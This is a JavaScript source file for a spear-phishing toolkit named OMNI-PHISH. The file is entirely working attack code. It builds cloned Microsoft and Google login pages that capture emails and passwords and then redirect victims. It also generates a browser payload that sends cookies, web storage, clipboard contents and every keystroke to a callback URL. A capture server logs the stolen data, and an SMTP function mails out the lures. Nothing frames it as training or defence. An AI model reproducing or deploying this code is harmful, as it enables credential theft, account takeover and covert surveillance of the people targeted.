const { spawn, exec } = require('child_process');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

class SpearPhisher {
  constructor(outputDir = './output/phishing') {
    this.outputDir = outputDir;
    this.campaignsDir = path.join(outputDir, 'campaigns');
    this.payloadsDir = path.join(outputDir, 'payloads');
    if (!fs.existsSync(this.campaignsDir)) fs.mkdirSync(this.campaignsDir, { recursive: true });
    if (!fs.existsSync(this.payloadsDir)) fs.mkdirSync(this.payloadsDir, { recursive: true });
  }

  generateCampaignId() {
    return 'camp_' + crypto.randomBytes(4).toString('hex') + '_' + Date.now();
  }

  async createPhishingPage(templateName, redirectURL, captureFields = ['email','password']) {
    const campId = this.generateCampaignId();
    const campPath = path.join(this.campaignsDir, campId);
    fs.mkdirSync(campPath, { recursive: true });

    const templates = {
      microsoft: this._microsoftTemplate,
      google: this._googleTemplate,
      generic: this._genericTemplate
    };

    const builder = templates[templateName] || templates.generic;
    const html = builder(redirectURL, captureFields, campId);
    fs.writeFileSync(path.join(campPath, 'index.html'), html);
    fs.writeFileSync(path.join(campPath, 'creds.json'), '[]');

    return { campId, path: campPath, url: `http://localhost:8080/${campId}/` };
  }

  async generateMaliciousLink(targetEmail, payloadType = 'js_payload', callbackURL) {
    const campId = this.generateCampaignId();
    const payloadFile = path.join(this.payloadsDir, `${campId}.js`);

    const jsPayload = this._buildJSPayload(callbackURL, campId);
    fs.writeFileSync(payloadFile, jsPayload);

    const html = `<!DOCTYPE html>
<html>
<head><title>Chargement...</title></head>
<body>
<p>Veuillez patienter...</p>
<script src="/payloads/${campId}.js"></script>
</body>
</html>`;
    const campPath = path.join(this.campaignsDir, campId);
    fs.mkdirSync(campPath, { recursive: true });
    fs.writeFileSync(path.join(campPath, 'index.html'), html);

    return {
      campId,
      link: `http://localhost:8080/${campId}/`,
      payloadPath: payloadFile,
      type: payloadType
    };
  }

  _buildJSPayload(callbackURL, campId) {
    return `(function(){
  const cb = '${callbackURL}';
  const cid = '${campId}';
  const data = {
    ua: navigator.userAgent,
    platform: navigator.platform,
    lang: navigator.language,
    cookies: document.cookie,
    referrer: document.referrer,
    url: location.href,
    screen: {w: screen.width, h: screen.height},
    timestamp: Date.now()
  };
  try {
    data.localStorage = JSON.stringify(localStorage);
  } catch(e){}
  try {
    data.sessionStorage = JSON.stringify(sessionStorage);
  } catch(e){}
  fetch(cb, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(data)});
  // Keylogger simple
  document.addEventListener('keydown', function(e){
    fetch(cb+'/kl', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({k:e.key,c:location.href,t:Date.now()})});
  });
  // Tentative exfiltration clipboard
  navigator.clipboard && navigator.clipboard.readText && navigator.clipboard.readText().then(t => {
    fetch(cb+'/clip', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({clip:t})});
  }).catch(()=>{});
})();`;
  }

  async startCaptureServer(port = 8080) {
    const http = require('http');
    const server = http.createServer((req, res) => {
      res.setHeader('Access-Control-Allow-Origin', '*');
      if (req.method === 'POST') {
        let body = '';
        req.on('data', d => body += d);
        req.on('end', () => {
          try {
            const data = JSON.parse(body);
            const logFile = path.join(this.outputDir, 'captured_' + Date.now() + '.json');
            fs.writeFileSync(logFile, JSON.stringify(data, null, 2));
          } catch(e) {}
          res.end('ok');
        });
      } else {
        res.end('OMNI-PHISH');
      }
    });
    server.listen(port, () => console.log(`[PHISH] Capture server on port ${port}`));
    return server;
  }

  async sendEmailSMTP(smtpConfig, to, subject, htmlBody, attachments = []) {
    const nodemailer = require('nodemailer');
    const transporter = nodemailer.createTransport(smtpConfig);
    const info = await transporter.sendMail({
      from: smtpConfig.from || smtpConfig.auth.user,
      to,
      subject,
      html: htmlBody,
      attachments
    });
    return { messageId: info.messageId, accepted: info.accepted };
  }

  _microsoftTemplate(redirectURL, fields, campId) {
    return `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Microsoft Login</title>
<style>body{font-family:Segoe UI,sans-serif;background:#f3f2f1;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.login-box{background:#fff;padding:40px;width:400px;box-shadow:0 2px 6px rgba(0,0,0,.2)}
h2{font-weight:300;color:#333}
input{width:100%;padding:10px;margin:10px 0;border:1px solid #ccc}
button{width:100%;padding:10px;background:#0078d4;color:#fff;border:none;cursor:pointer}
</style></head>
<body>
<div class="login-box">
<img src="https://logincdn.msauth.net/shared/1.0/content/images/microsoft_logo_ee5c8d9fb6248c938fd0dc19370e90bd.svg" width="100">
<h2>Connexion</h2>
<form id="f" onsubmit="return x()">
<input type="email" id="e" placeholder="E-mail, téléphone ou Skype" required>
<input type="password" id="p" placeholder="Mot de passe" required>
<button type="submit">Suivant</button>
</form>
</div>
<script>
function x(){
  const d={email:document.getElementById('e').value,password:document.getElementById('p').value,camp:'${campId}',ts:Date.now()};
  fetch('/capture', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(d)});
  setTimeout(()=>window.location='${redirectURL}',1500);
  return false;
}
</script>
</body></html>`;
  }

  _googleTemplate(redirectURL, fields, campId) {
    return `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Google Connexion</title>
<style>body{font-family:Roboto,sans-serif;background:#fff;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{border:1px solid #dadce0;border-radius:8px;padding:48px 40px 36px;width:450px}
h2{font-size:24px;font-weight:400;color:#202124}
input{width:100%;padding:13px 15px;margin:8px 0;border:1px solid #dadce0;border-radius:4px;font-size:16px}
button{width:100%;padding:10px;background:#1a73e8;color:#fff;border:none;border-radius:4px;font-size:14px;font-weight:500}
</style></head>
<body>
<div class="box">
<img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" width="75">
<h2>Connexion</h2>
<p>Utiliser votre compte Google</p>
<form id="f" onsubmit="return x()">
<input type="email" id="e" placeholder="E-mail ou téléphone" required>
<input type="password" id="p" placeholder="Mot de passe" required>
<button type="submit">Suivant</button>
</form>
</div>
<script>
function x(){
  const d={email:document.getElementById('e').value,password:document.getElementById('p').value,camp:'${campId}',ts:Date.now()};
  fetch('/capture', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(d)});
  setTimeout(()=>window.location='${redirectURL}',1500);
  return false;
}
</script>
</body></html>`;
  }

  _genericTemplate(redirectURL, fields, campId) {
    const inputs = fields.map(f => `<input type="${f==='password'?'password':'text'}" id="${f}" placeholder="${f}" required>`).join('');
    return `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Authentification</title>
<style>body{font-family:sans-serif;background:#f5f5f5;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}
.box{background:#fff;padding:40px;border-radius:8px;box-shadow:0 4px 12px rgba(0,0,0,.1);width:360px}
h2{margin-top:0}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:4px}
button{width:100%;padding:12px;background:#222;color:#fff;border:none;border-radius:4px;cursor:pointer}
</style></head>
<body>
<div class="box">
<h2>Connexion sécurisée</h2>
<form id="f" onsubmit="return x()">${inputs}<button type="submit">Connexion</button></form>
</div>
<script>
function x(){
  const d={camp:'${campId}',ts:Date.now()};
  ${fields.map(f => `d.${f}=document.getElementById('${f}').value;`).join('')}
  fetch('/capture', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(d)});
  setTimeout(()=>window.location='${redirectURL}',1500);
  return false;
}
</script>
</body></html>`;
  }
}

module.exports = SpearPhisher;

